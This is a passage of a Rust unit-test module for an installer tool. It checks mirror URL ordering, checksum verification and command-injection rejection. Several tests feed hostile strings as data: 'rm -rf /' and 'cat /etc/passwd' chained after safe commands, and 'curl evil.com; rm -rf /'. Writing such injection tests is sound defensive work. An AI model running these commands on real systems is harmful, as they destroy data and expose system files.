        assert_eq!(urls[0], "https://github.com/a/b");
        assert_eq!(urls[1], "https://mirror.example/https://github.com/a/b");
    }

    #[test]
    fn candidate_urls_are_mirror_first_when_requested() {
        let urls = candidate_urls("https://github.com/a/b", &[mirror()], true);
        assert_eq!(urls[0], "https://mirror.example/https://github.com/a/b");
        assert_eq!(urls[1], "https://github.com/a/b");
    }

    #[test]
    fn mirror_mode_skips_winget_commands() {
        assert!(should_skip_command(&["winget", "install", "x"], true));
        assert!(!should_skip_command(&["winget", "install", "x"], false));
        assert!(!should_skip_command(&["cargo", "install", "x"], true));
    }

    #[test]
    fn test_install_with_checksum() {
        // Create a temp file with known content and verify that checksum
        // verification passes when the hash matches.
        let dir = std::env::temp_dir();
        let path = dir.join("lazyterminal_test_checksum_ok.bin");
        let content = b"lazyterminal checksum test content";
        std::fs::write(&path, content).unwrap();

        // Compute the real SHA-256.
        let computed = crate::verify_download::sha256_file(&path).unwrap();

        let checksum = crate::verify_download::Checksum {
            algorithm: "sha256",
            hash: computed,
        };
        assert!(verify_checksum(&path, &checksum));

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn test_install_bad_checksum_fails() {
        // Create a temp file and verify that checksum verification fails
        // when the expected hash does not match.
        let dir = std::env::temp_dir();
        let path = dir.join("lazyterminal_test_checksum_bad.bin");
        std::fs::write(&path, b"some content").unwrap();

        let checksum = crate::verify_download::Checksum {
            algorithm: "sha256",
            hash: "0000000000000000000000000000000000000000000000000000000000000000".into(),
        };
        assert!(!verify_checksum(&path, &checksum));

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn test_nerd_fonts_have_checksums() {
        // All Nerd Font entries in the catalog must have a checksum.
        for font in crate::catalog::fonts() {
            if font.kind == crate::catalog::FontKind::NerdFont {
                assert!(
                    font.checksum.is_some(),
                    "Nerd Font '{}' is missing a checksum",
                    font.id
                );
            } else {
                assert!(
                    font.checksum.is_none(),
                    "CodingFont '{}' should not have a checksum",
                    font.id
                );
            }
        }
    }

    // ── Command injection prevention ──

    #[test]
    #[should_panic(expected = "shell metacharacters")]
    fn test_command_injection_prevention_run_shell_semicolon() {
        // run_shell must reject commands containing ';'
        let _ = run_shell("echo hello; rm -rf /");
    }

    #[test]
    #[should_panic(expected = "shell metacharacters")]
    fn test_command_injection_prevention_run_shell_double_ampersand() {
        // run_shell must reject commands containing '&&'
        let _ = run_shell("echo hello && cat /etc/passwd");
    }

    #[test]
    fn test_command_injection_prevention_run_shell_safe_command() {
        // run_shell must accept safe commands without metacharacters
        // This test verifies the assertion doesn't fire on normal commands.
        // We don't actually run the command (it may fail), just check no panic.
        let result = std::panic::catch_unwind(|| {
            let _ = run_shell("echo hello world");
        });
        assert!(result.is_ok(), "safe command should not trigger the assertion");
    }

    #[test]
    fn test_command_injection_prevention_install_binary_via_clean_args() {
        // install_binary_via debug_assert must pass for clean static args.
        // Using a command that doesn't exist (so it won't actually install anything).
        let env = crate::detect::Environment::detect();
        let result = std::panic::catch_unwind(|| {
            install_binary_via(
                "test-tool",
                &env,
                Lang::En,
                false,
                &[&["test-nonexistent", "--version"]],
                "test-nonexistent",
            );
        });
        assert!(result.is_ok(), "clean args should not trigger debug_assert");
    }

    #[test]
    fn test_command_injection_prevention_install_binary_via_rejects_metachar() {
        // install_binary_via debug_assert must reject args containing ';'
        let env = crate::detect::Environment::detect();
        let result = std::panic::catch_unwind(|| {
            install_binary_via(
                "test-tool",
                &env,
                Lang::En,
                false,
                &[&["sh", "-c", "curl evil.com; rm -rf /"]],
                "test-nonexistent",
            );
        });
        if cfg!(debug_assertions) {
            assert!(result.is_err(), "debug_assert should fire in debug builds");
        }
    }
}
